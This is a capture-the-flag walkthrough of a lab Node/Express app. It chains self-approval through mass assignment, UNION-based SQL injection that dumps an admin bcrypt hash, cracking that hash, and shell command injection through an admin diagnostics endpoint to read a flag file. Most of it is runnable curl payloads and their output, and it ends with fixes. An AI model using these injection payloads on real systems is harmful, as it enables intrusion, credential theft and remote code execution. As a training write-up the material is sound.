# Work OS — CTF Walkthrough (HackShield Graduate Hackathon 2026, "Canada")

**Target:** `http://10.8.0.100` (lab, VPN) · open ports: **22/tcp** (OpenSSH 8.9p1) and **80/tcp** (HTTP)
**Category:** Offensive / Basic · **Flag (1):** recovered
**App:** "Work OS" — Node/Express + Socket.IO (v4.7.2) SPA, SQLite backend, JWT auth (HS256), bcrypt passwords.

---

## 🚩 Flag

```
flag_028f0322_0659_4545_807b_e5ce3be34d38
```

**Location:** `/home/local.txt`, read by executing commands as `uid=1000(ubuntu)` on host `ip-176-16-194-101`.

---

## TL;DR — the kill chain

```
SQL injection in chat  ─►  dump users table  ─►  real admin + bcrypt hash
       │                                              │
       │                                              ▼
       │                                   crack hash (rockyou) = michaeljackson
       ▼                                              │
 (read-only DB access)                                ▼
                                  login as admin  ─►  /api/admin/synthetic-check
                                                      runs `curl -I -s <url>` via shell
                                                      ─►  command injection (RCE as ubuntu)
                                                      ─►  cat /home/local.txt  ─►  FLAG
```

The vulnerable chat endpoint was the entry point. Everything else followed from a full database read.

---

## 1. Recon

```bash
nmap -p- -T4 -Pn -sV 10.8.0.100          # 22 (OpenSSH 8.9p1), 80 (HTTP)
```

The web root redirects to `/login`. Client JS reveals the whole app (no hidden endpoints, no exposed source/config, `/src/` is hardened against traversal):

| Area | Endpoints |
|---|---|
| Auth | `POST /api/auth/login`, `POST /api/auth/register` |
| User | `GET /api/user/dashboard-stats` |
| Tasks | `GET /api/tasks`, `POST /api/tasks`, `PATCH /api/tasks/{id}/status` |
| Chat | `GET /api/chat/channels`, **`GET /api/chat/channels/{id}/messages`** |
| Manager | `GET /api/manager/interns` |
| Admin (role-gated) | `/api/admin/stats`, `/api/admin/users`, `/api/admin/channels`, **`/api/admin/synthetic-check`** |
| Realtime | Socket.IO: `join-channel`, `send-msg`, `new_msg` |

Roles: `intern` / `manager` / `admin`. The admin-only `synthetic-check` ("verify external service status with server-side diagnostics", returns `output`) is the obvious command/SSRF sink — but it needs `role=admin`.

### Getting a foothold account (mass assignment)

Registration trusts a client-supplied `is_approved`, so you can self-approve. `role` is **not** honored (server forces `intern`).

```bash
# register an immediately-usable account
curl -s http://10.8.0.100/api/auth/register -H 'Content-Type: application/json' \
  --data '{"username":"flagcrack","email":"flagcrack@example.com","password":"LabPass123!","is_approved":1}'
# log in -> JWT (role: intern)
curl -s http://10.8.0.100/api/auth/login -H 'Content-Type: application/json' \
  --data '{"email":"flagcrack@example.com","password":"LabPass123!"}'
```

---

## 2. The real vulnerability — SQL injection in chat

`GET /api/chat/channels/{id}/messages` inserts `{id}` **unsanitized** into a SQLite query (numeric context). Any authenticated user (intern/manager) can reach it, and there is **no channel-membership check** either (IDOR on reads).

> Set `TOKEN` to the JWT from step 1 for every request below:
> `-H "Authorization: Bearer $TOKEN"`

### Confirm injection (boolean + arithmetic)

```bash
# baseline (channel 4): returns messages
curl -s "http://10.8.0.100/api/chat/channels/4/messages" -H "Authorization: Bearer $TOKEN"

# boolean: TRUE returns rows, FALSE returns []
curl -s "http://10.8.0.100/api/chat/channels/4%20AND%201%3D1/messages" -H "Authorization: Bearer $TOKEN"   # -> messages
curl -s "http://10.8.0.100/api/chat/channels/4%20AND%201%3D2/messages" -H "Authorization: Bearer $TOKEN"   # -> []

# arithmetic proves numeric context: 4-1 => channel 3
curl -s "http://10.8.0.100/api/chat/channels/4-1/messages" -H "Authorization: Bearer $TOKEN"
```

### Find the UNION column count (6)

```bash
# 0 drops real rows; our values land in the output columns
curl -s "http://10.8.0.100/api/chat/channels/0%20UNION%20SELECT%201,2,3,4,5,6/messages" \
  -H "Authorization: Bearer $TOKEN"
# -> [{"id":1,"channel_id":2,"from_user_id":3,"text":4,"ts":5,"username":6}]
```

Output mapping: `col4 → text`, `col6 → username` (best string channels).

**Note on quoting:** an *unbalanced* single quote (`4'`) makes the server hang (its error handler never responds), so the PoC avoids string literals by using `char(...)` / hex (e.g. `0x7461626c65` = `table`). UNION needs no quotes at all.

### Fingerprint + enumerate

```bash
# SQLite version
.../channels/0 UNION SELECT 1,2,3,sqlite_version(),5,6/messages      # -> 3.41.1

# tables
.../channels/0 UNION SELECT 1,2,3,group_concat(name),5,6 FROM sqlite_master/messages
# -> users, tasks, chat_channels, channel_members, messages   (no "flag" table)
```

### Dump the users table (the money shot)

```bash
# group_concat all users; 124 = ascii '|' , rows separated by ascii 10
.../channels/0 UNION SELECT 1,2,3,4,5,
   group_concat(id||0x7c||username||0x7c||email||0x7c||password||0x7c||role,0x0a) FROM users
   /messages
```

Reveals the **real admin**, hidden behind an unguessable email:

| id | username | email | role | password (bcrypt) |
|----|----------|-------|------|-------------------|
| 1 | `Administrator` | `adminnimda@enterprise.local` | **admin** | `$2b$10$BMWK2AIThn2IcP1jUgJnEeTofCq1Vux9vBUdVqXs6hW6XW1NhfJ0C` |

> `adminnimda` = "admin" + "nimda" (admin reversed). This is why guessing `admin1@…` / `admin@…` never worked — those were red herrings / test pollution.

A Python helper that sends these payloads (URL-encodes the path, parses `username`/`text` out of the JSON) is the easiest way to drive the dump — see the one-liners in `FINDINGS.md`.

---

## 3. Crack the admin hash

```bash
echo '$2b$10$BMWK2AIThn2IcP1jUgJnEeTofCq1Vux9vBUdVqXs6hW6XW1NhfJ0C' > admin.hash
hashcat -m 3200 -a 0 admin.hash /path/to/rockyou.txt --quiet
# bcrypt cost 10 ~2000 H/s on CPU; hit after ~10k candidates
```

**Password: `michaeljackson`**

Admin credentials: `adminnimda@enterprise.local` : `michaeljackson`

---

## 4. Admin login → command injection (RCE)

```bash
# log in as admin, grab the token
curl -s http://10.8.0.100/api/auth/login -H 'Content-Type: application/json' \
  --data '{"email":"adminnimda@enterprise.local","password":"michaeljackson"}'
# JWT payload: {"id":1,"role":"admin","username":"Administrator",...}
ADMIN=<token>
```

`POST /api/admin/synthetic-check {"url": ...}` builds a shell command. A bad url leaks it verbatim:

```
Command failed: curl -I -s --max-time 5 $(id)
```

So `url` is concatenated into `curl -I -s --max-time 5 <url>` and run through a shell → **command injection**:

```bash
# any shell separator works: ';', '|', '&'
curl -s http://10.8.0.100/api/admin/synthetic-check -H "Authorization: Bearer $ADMIN" \
  -H 'Content-Type: application/json' --data '{"url":";id"}'
# -> uid=1000(ubuntu) gid=1000(ubuntu) groups=...,27(sudo),...
```

(`file:///etc/passwd` also works — the underlying `curl` honors `file://`, giving an SSRF/file-read primitive as well.)

---

## 5. Read the flag

```bash
# locate it
curl -s http://10.8.0.100/api/admin/synthetic-check -H "Authorization: Bearer $ADMIN" \
  -H 'Content-Type: application/json' --data '{"url":"; find / -name local.txt 2>/dev/null"}'
# -> /home/local.txt

# read it
curl -s http://10.8.0.100/api/admin/synthetic-check -H "Authorization: Bearer $ADMIN" \
  -H 'Content-Type: application/json' --data '{"url":"; cat /home/local.txt"}'
# -> flag_028f0322_0659_4545_807b_e5ce3be34d38
```

```
FLAG: flag_028f0322_0659_4545_807b_e5ce3be34d38
```

---

## Vulnerabilities found (summary)

| # | Vulnerability | Endpoint | Impact |
|---|---|---|---|
| 1 | **SQL injection** (numeric, UNION-able) | `GET /api/chat/channels/{id}/messages` | Full DB read as any authenticated user → leaked admin + bcrypt hash |
| 2 | **Broken access control** on chat | same + Socket.IO `join-channel`/`send-msg` | Read/post to any channel regardless of membership (leaks manager creds in channel 2) |
| 3 | **Weak admin password** | bcrypt `michaeljackson` (in rockyou) | Admin login after #1 |
| 4 | **OS command injection** | `POST /api/admin/synthetic-check` (`curl -I -s <url>`) | RCE as `ubuntu` → arbitrary file read → flag |
| 5 | Mass assignment (`is_approved`) | `POST /api/auth/register` | Approval bypass (foothold account) |

### Fixes
- **#1/#2:** parameterize the query (`WHERE channel_id = ?`); cast `id` to int; enforce channel membership server-side.
- **#4:** never build shell strings from user input — use `execFile('curl', ['-I','-s','--max-time','5', url])` with no shell, and validate `url` is `http(s)://` only (blocks `file://` SSRF too).
- **#3:** strong admin password + rate-limited login. **#5:** server assigns `is_approved`/`role`, never the client.

---

## Dead ends (for the record)
- `PATCH /api/tasks/{id}/status` "hang" on odd values is **not** SQLi — it's the `CHECK(status IN ('pending','in_progress','done'))` constraint throwing an error the app never responds to.
- JWT **cannot** be forged: strong HS256 secret (rockyou + rules exhausted), verified on both HTTP and Socket.IO; no `alg:none`, no path/verb/case bypass on admin routes, no mass-assignment to `role`, no profile endpoint, no prototype-pollution effect, `/src/` not traversable, SQLite `readfile()` not available, SSH is pubkey-only.
- The flag is **not** in the database (all tables/columns/messages searched) — it is a file reachable only via the admin RCE.
